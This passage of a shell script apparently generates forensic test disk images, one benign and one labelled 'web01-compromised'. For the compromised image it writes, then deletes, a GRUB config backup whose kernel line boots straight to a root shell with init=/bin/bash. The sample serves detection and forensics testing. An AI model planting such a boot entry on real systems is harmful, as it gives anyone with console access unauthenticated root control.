fat_put "$boot_fs" ::/grub/grub.cfg.bak "2026-12-20 02:47:00" <<'EOF'
# attacker test: boot straight to a root shell
linux /boot/vmlinuz-6.1.0-28-amd64 root=LABEL=ROOTFS rw init=/bin/bash
EOF
mdel -i "$boot_fs" ::/grub/grub.cfg.bak

echo "[malicious] assembling MBR disk: malicious/disk/web01-compromised.img"
mal_img="$samples/malicious/disk/web01-compromised.img"
mbr_disk "$mal_img" 69632 "label: dos
label-id: 0x7eb01c0d
unit: sectors
start=2048, size=16384, type=e, bootable
start=18432, size=49152, type=83"
place "$mal_img" "$boot_fs" 2048
place "$mal_img" "$root_fs" 18432

# ------------------------------------------------------------------ self-check
if command -v fsstat > /dev/null; then
    echo "[check]"
    fsstat -o 2048 "$benign_img" | grep -E '^(Volume Name|Unmounted)'
    fsstat -o 18432 "$mal_img" | grep -E '^(Volume Name|Unmounted)'
fi
ls -l "$benign_img" "$mal_img"
